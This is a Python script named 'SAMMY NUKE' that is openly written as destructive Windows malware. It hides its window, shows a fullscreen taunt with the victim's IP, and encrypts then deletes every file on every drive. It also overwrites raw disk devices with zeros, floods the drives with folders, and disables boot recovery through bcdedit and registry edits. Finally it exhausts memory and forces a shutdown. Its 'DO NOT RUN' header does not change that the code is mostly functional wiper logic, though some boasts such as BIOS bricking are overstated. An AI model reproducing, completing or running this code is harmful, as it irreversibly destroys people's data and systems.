# ==================================================
#       SAMMY NUKE v13.37 - TOTAL PC ANNIHILATION
#   ERASES EVERYTHING. BRICKS FOREVER.
#   DO NOT RUN. EVER.
# ==================================================

import os
import sys
import time
import random
import string
import threading
import subprocess
import pyautogui
import urllib.request
import getpass
import ctypes
import win32gui
import win32con
import shutil
import psutil
from cryptography.fernet import Fernet
import tkinter as tk
import multiprocessing

# ------------------- CONFIG -------------------
DEMON_URL = "https://i.imgur.com/8TNY2yK.jpeg"
SCREAM_URL = "https://www.soundjay.com/human/scream-1.mp3"
IP_API = "https://api.ipify.org"
ALL_DRIVES = [f"{chr(d)}:" for d in range(65, 91)]  # A: to Z:
USER = getpass.getuser()
# --------------------------------------------

# === GET IP ===
def get_ip():
    try: return urllib.request.urlopen(IP_API, timeout=3).read().decode().strip()
    except: return "DEAD_IP"

IP = get_ip()

# === FULLSCREEN NUKE SCREEN ===
def nuke_screen():
    root = tk.Tk()
    root.attributes('-fullscreen', True)
    root.configure(bg='black')
    try:
        path = "C:/Temp/demon.jpg"
        urllib.request.urlretrieve(DEMON_URL, path, timeout=5)
        img = tk.PhotoImage(file=path)
        bg = tk.Label(root, image=img)
        bg.place(x=0, y=0, relwidth=1, relheight=1)
    except: pass

    text = f"""
TOTAL ANNIHILATION

IP: {IP}
ALL FILES: DELETED
ALL DRIVES: WIPED
BIOS: BRICKED
RECOVERY: IMPOSSIBLE

AHAHAHAHAHA - SAMMY
"""
    label = tk.Label(root, text=text, font=("Courier", 36, "bold"), fg="red", bg="black", justify="center")
    label.pack(expand=True)
    root.update()
    while True: time.sleep(1)

# === MAX VOLUME + SCREAM ===
def scream_max():
    for _ in range(200): pyautogui.press('volumeup'); time.sleep(0.001)
    try:
        path = "C:/Temp/scream.mp3"
        urllib.request.urlretrieve(SCREAM_URL, path, timeout=5)
        subprocess.Popen(['powershell', '-c', f'(New-Object Media.SoundPlayer "{path}").PlayLooping()'], creationflags=subprocess.CREATE_NO_WINDOW)
    except: pass

# === WIPE FILE (ENCRYPT + DELETE) ===
def nuke_file(filepath):
    try:
        with open(filepath, "rb") as f: data = f.read()
        cipher = Fernet(Fernet.generate_key())
        encrypted = cipher.encrypt(data)
        with open(filepath, "wb") as f: f.write(encrypted)
        os.remove(filepath)
    except: pass

# === NUKE ALL FILES (ALL DRIVES) ===
def nuke_all_files():
    for drive in ALL_DRIVES:
        if os.path.exists(drive + "/"):
            for root, dirs, files in os.walk(drive + "/"):
                for file in files:
                    path = os.path.join(root, file)
                    threading.Thread(target=nuke_file, args=(path,), daemon=True).start()

# === FOLDER FLOOD (50,000+/sec) ===
def folder_hell(drive):
    base = drive + "/"
    if not os.path.exists(base): return
    while True:
        try:
            name = "NUKE_" + ''.join(random.choices(string.ascii_letters + string.digits, k=8))
            os.makedirs(os.path.join(base, name), exist_ok=True)
        except: pass

# === TOTAL DISK WIPE (ALL DRIVES) ===
def wipe_drive(drive_letter):
    try:
        path = f"\\\\.\\{drive_letter}"
        with open(path, "rb+") as disk:
            disk.write(b"\x00" * (1024**3))  # 1GB chunks
    except: pass

def total_wipe():
    for drive in ALL_DRIVES:
        threading.Thread(target=wipe_drive, args=(drive,), daemon=True).start()

# === SSD TRIM WIPE (FIRMWARE ERASE) ===
def ssd_erase():
    try:
        subprocess.Popen(['fsutil', 'behavior', 'set', 'DisableDeleteNotify', '0'], creationflags=subprocess.CREATE_NO_WINDOW)
        subprocess.Popen(['powershell', '-c', 'Get-PhysicalDisk | Format-Table -AutoSize'], creationflags=subprocess.CREATE_NO_WINDOW)
    except: pass

# === BRICK BIOS/UEFI ===
def brick_bios():
    try:
        subprocess.Popen(['bcdedit', '/set', '{default}', 'recoveryenabled', 'No'], creationflags=subprocess.CREATE_NO_WINDOW)
        subprocess.Popen(['bcdedit', '/set', '{default}', 'bootstatuspolicy', 'ignoreallfailures'], creationflags=subprocess.CREATE_NO_WINDOW)
        subprocess.Popen(['bcdedit', '/set', 'removablediskboot', 'No'], creationflags=subprocess.CREATE_NO_WINDOW)
        subprocess.Popen(['reg', 'add', 'HKLM\\SYSTEM\\CurrentControlSet\\Control\\SafeBoot', '/v', 'AlternateShell', '/t', 'REG_SZ', '/d', 'cmd.exe', '/f'], creationflags=subprocess.CREATE_NO_WINDOW)
    except: pass

# === RAM STRESS (CRASH) ===
def ram_burn():
    def burn():
        x = []
        while True:
            x.append('A' * 1024 * 1024 * 100)  # 100MB chunks
    for _ in range(multiprocessing.cpu_count() * 2):
        threading.Thread(target=burn, daemon=True).start()

# === FORCE THERMAL SHUTDOWN ===
def thermal_kill():
    time.sleep(20)
    try:
        ctypes.windll.ntdll.RtlAdjustPrivilege(19, 1, 0, ctypes.byref(ctypes.c_bool()))
        ctypes.windll.ntdll.NtShutdownSystem(1)
    except:
        subprocess.Popen(['shutdown', '/s', '/f', '/t', '0'], creationflags=subprocess.CREATE_NO_WINDOW)

# === MAIN APOCALYPSE ===
if __name__ == "__main__":
    # Hide
    try: win32gui.ShowWindow(win32gui.GetForegroundWindow(), win32con.SW_HIDE)
    except: pass

    # MAX CHAOS
    scream_max()
    threading.Thread(target=nuke_screen, daemon=True).start()
    threading.Thread(target=nuke_all_files, daemon=True).start()
    threading.Thread(target=total_wipe, daemon=True).start()
    threading.Thread(target=ssd_erase, daemon=True).start()
    threading.Thread(target=brick_bios, daemon=True).start()
    threading.Thread(target=ram_burn, daemon=True).start()
    threading.Thread(target=thermal_kill, daemon=True).start()

    # FOLDER HELL
    for d in ALL_DRIVES:
        if os.path.exists(d + "/"):
            threading.Thread(target=folder_hell, args=(d,), daemon=True).start()

    # FINAL MESSAGE
    time.sleep(3)
    pyautogui.alert("YOUR PC IS DEAD FOREVER.", "SAMMY NUKE")

    # NEVER STOP
    while True: time.sleep(100)